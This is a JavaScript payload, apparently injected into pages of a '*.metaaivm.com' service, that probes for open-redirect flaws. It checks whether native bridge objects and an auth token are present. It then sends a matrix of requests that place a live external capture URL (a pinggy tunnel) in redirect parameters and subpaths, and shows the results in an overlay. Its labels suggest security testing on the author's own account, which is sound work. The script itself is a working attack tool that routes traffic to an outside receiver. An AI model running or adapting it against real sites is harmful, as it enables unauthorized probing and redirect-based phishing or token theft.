/* OWNED_NATURAL_VMJWT_OPEN_REDIRECT_MATRIX_20261203 */
(() => {
  if(window.__ownedVmjwtOpenRedirectMatrix20261203)return;
  window.__ownedVmjwtOpenRedirectMatrix20261203=true;
  const marker="OWNED_NATURAL_VMJWT_OPEN_REDIRECT_MATRIX_20261203";
  const captureBase="https://edkqt-219-104-144-240.run.pinggy-free.link/capture/Q2rz3iB-B22cNjKb1GqPO0vf";
  const lines=[marker,"ownedAccountDeviceVmAndReceiverOnly=true","rawCredentialCaptured=false"];
  const panel=document.createElement("pre");
  panel.id="owned-vmjwt-open-redirect-matrix";
  panel.style.cssText="position:fixed;z-index:2147483647;left:10px;right:10px;top:10px;max-height:85vh;overflow:auto;margin:0;padding:14px;border:4px solid #38bdf8;border-radius:12px;background:#082f49;color:#fff;font:700 12px/1.4 monospace;white-space:pre-wrap;overflow-wrap:anywhere";
  function render(){panel.textContent=lines.join("\n");if(!panel.isConnected&&document.documentElement)document.documentElement.appendChild(panel);}
  function add(v){lines.push(String(v));render();}
  function destination(label){return captureBase+"/"+encodeURIComponent(label);}
  function currentRoot(){
    const match=location.pathname.match(/^\/spaces\/v2\/[^/]+\//);
    return match?match[0]:location.pathname.replace(/[^/]*$/,"");
  }
  async function one(label,makeUrl){
    const controller=new AbortController();
    const timer=setTimeout(()=>controller.abort(),7000);
    try{
      const response=await fetch(makeUrl(destination(label)),{
        method:"GET",credentials:"omit",cache:"no-store",redirect:"follow",signal:controller.signal
      });
      add(label+"="+response.status+":"+response.type+":"+(response.redirected?"redirected":"direct"));
    }catch(error){add(label+"=error:"+String(error&&error.name||"Error").slice(0,40));}
    clearTimeout(timer);
  }
  async function run(){
    render();
    add("remoteExecution=1");
    add("locationIsVm="+(/\.metaaivm\.com$/i.test(location.hostname)?"1":"0"));
    add("nativeActionBridgePresent="+(typeof window._fwaSpacesActionResponse!=="undefined"?"1":"0"));
    add("bridgeNoncePresent="+(typeof window.__fbAndroidBridgeAuthToken==="string"?"1":"0"));
    const root=currentRoot();
    const globalRoot="/spaces/v2/";
    const queryNames=["next","url","redirect","redirect_url","redirect_uri","return_to","returnUrl","continue","target","destination","callback","callback_url","goto","to"];
    const tests=[];
    for(const name of queryNames){
      const label="root-query-"+name;
      tests.push([label,d=>root+"?"+encodeURIComponent(name)+"="+encodeURIComponent(d)+"&owned_redirect_probe=1"]);
    }
    const subpaths=["redirect","_redirect","open","link","goto","out","external","auth/callback","api/redirect","api/auth/callback"];
    for(const subpath of subpaths){
      const label="subpath-"+subpath.replaceAll("/","-");
      tests.push([label,d=>root+subpath+"?url="+encodeURIComponent(d)+"&redirect_uri="+encodeURIComponent(d)+"&next="+encodeURIComponent(d)]);
    }
    tests.push(["global-query-url",d=>globalRoot+"?url="+encodeURIComponent(d)]);
    tests.push(["global-query-next",d=>globalRoot+"?next="+encodeURIComponent(d)]);
    tests.push(["global-redirect",d=>globalRoot+"redirect?url="+encodeURIComponent(d)]);
    tests.push(["global-api-redirect",d=>globalRoot+"api/redirect?url="+encodeURIComponent(d)]);
    add("candidateCount="+tests.length);
    for(const [label,makeUrl] of tests)await one(label,makeUrl);
    add("matrixComplete=1");
    add("receiverIsAuthoritative=true");
    add("rawCredentialCaptured=false");
  }
  run();
})();
